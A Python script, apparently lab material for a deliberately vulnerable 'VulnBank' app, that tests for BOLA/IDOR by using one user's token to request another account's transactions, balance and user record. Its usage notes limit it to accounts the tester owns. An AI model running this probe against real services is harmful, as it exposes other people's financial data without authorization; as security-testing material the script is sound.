#!/usr/bin/env python3
"""
Check VulnBank for BOLA / IDOR: does my token let me read *other* accounts?

BOLA (Broken Object Level Authorization) happens when an endpoint trusts the
object id in the request instead of checking that the id belongs to the caller.
Here the account number and user id travel in the URL, so the test is simple:
log in as one user, then ask for a *different* user's objects and see what
comes back.

Authorized use only. Point --victim-account / --victim-id at accounts you own
(register a second test account as the "victim"). Never dump real users' data.

Example:
    python3 bola_probe.py --base https://vulnbank.org \\
        --token <attacker_jwt> \\
        --mine-account 1962747082 \\
        --victim-account 3649544468 --victim-id 11367
"""

import argparse
import json
import urllib.request
import urllib.error


def get_json(base_url, path, token):
    """GET an endpoint with the bearer token. Return (status, parsed_body)."""
    url = f"{base_url.rstrip('/')}{path}"
    request = urllib.request.Request(
        url,
        headers={"Authorization": f"Bearer {token}", "User-Agent": "day05-bola-probe"},
    )
    try:
        with urllib.request.urlopen(request, timeout=20) as response:
            return response.status, json.loads(response.read().decode())
    except urllib.error.HTTPError as error:
        return error.code, None


def check(label, base_url, path, token, owner):
    """Run one request and print whether it exposed the given owner's data."""
    status, body = get_json(base_url, path, token)
    exposed = status == 200 and body is not None

    print(f"\n[{label}] GET {path}")
    print(f"    status : HTTP {status}")
    if exposed:
        # The account_number / username in the body tells us whose data we got.
        returned = body.get("account_number") or body.get("user", {}).get("account_number")
        print(f"    result : returned data for account {returned}")
        if owner == "victim":
            print("    verdict: BOLA CONFIRMED (read another user's object)")
    else:
        print("    verdict: rejected or empty")


def main():
    parser = argparse.ArgumentParser(description="Probe VulnBank for BOLA / IDOR.")
    parser.add_argument("--base", required=True, help="target base URL")
    parser.add_argument("--token", required=True, help="attacker's own JWT")
    parser.add_argument("--mine-account", required=True, help="attacker's account number (baseline)")
    parser.add_argument("--victim-account", required=True, help="a second account you own")
    parser.add_argument("--victim-id", required=True, help="that second account's user id")
    args = parser.parse_args()

    # Baseline: confirm the token works on the attacker's own account first.
    check("baseline / own account", args.base,
          f"/api/transactions?account_number={args.mine_account}", args.token, "mine")

    # The actual tests: same token, someone else's object ids.
    check("victim transactions", args.base,
          f"/api/transactions?account_number={args.victim_account}", args.token, "victim")
    check("victim balance", args.base,
          f"/check_balance/{args.victim_account}", args.token, "victim")
    check("victim user object", args.base,
          f"/api/v3/user/{args.victim_id}", args.token, "victim")


if __name__ == "__main__":
    main()
